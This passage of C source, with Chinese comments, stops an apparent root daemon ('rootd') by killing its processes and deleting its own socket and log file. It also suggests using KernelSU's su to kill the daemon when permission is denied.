			LOG("[rootd-stop] killed pid=%d", pid);
			killed++;
		} else if (errno == EPERM) {
			ERR("[rootd-stop] pid=%d 杀不掉（EPERM）：", pid);
			ERR("[rootd-stop]   你是 uid %u，rootd 是 uid 0",
			    (unsigned)getuid());
			ERR("[rootd-stop]   用 KSU 的 su 杀：");
			ERR("[rootd-stop]     su -c 'kill -9 %d'", pid);
		}
	}
	closedir(d);

	(void)unlink(KH_ROOTD_SOCK);
	(void)unlink(KH_ROOTD_LOG);
	if (killed)
		LOG("[rootd-stop] 已停止 %d 个", killed);
	else
		LOG("[rootd-stop] rootd 未在运行");
	return 0;
}

/*
 * 仅清理文件残留，不碰进程。
 * clean 在步骤 ④ 已经用 SIGKILL 把 rootd 干掉了，
 * 此时再调 rootd_stop() 只会多打两行“未在运行”。
 * 但日志文件还是要删，所以单独抽一个。
 */
void rootd_remove_logfile(void)
{
	(void)unlink(KH_ROOTD_SOCK);
	(void)unlink(KH_ROOTD_LOG);
}
